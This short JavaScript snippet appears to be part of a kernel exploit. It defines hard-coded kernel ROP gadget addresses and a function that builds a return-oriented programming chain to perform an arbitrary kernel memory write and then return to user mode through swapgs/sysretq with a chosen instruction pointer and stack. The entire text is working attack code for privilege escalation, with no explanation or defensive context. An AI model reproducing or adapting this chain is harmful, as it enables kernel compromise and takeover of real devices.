const POP_RAX_RET    = 0xffffffff80498da9n;
const POP_RBX_RET    = 0xffffffff80465641n;
const WRITE_RBX_RAX  = 0xffffffff8048703fn; 
const POP_RCX_RET    = 0xffffffff804993ban;
const POP_R11_RET    = 0xffffffff81e97eb1n;
const POP_RSP_RET    = 0xffffffff8049974an;
const SWAPGS_SYSRETQ = 0xffffffff8045fd14n;

function buildRopChain(targetWrite, valueToWrite, userRip, userStack) {
    return [
        POP_RBX_RET, targetWrite,
        POP_RAX_RET, valueToWrite,
        WRITE_RBX_RAX, 
        0n, 0n, 0n, 0n, 0n, 
        POP_RCX_RET, userRip,
        POP_R11_RET, 0x202n,
        POP_RSP_RET, userStack,
        SWAPGS_SYSRETQ
    ];
}
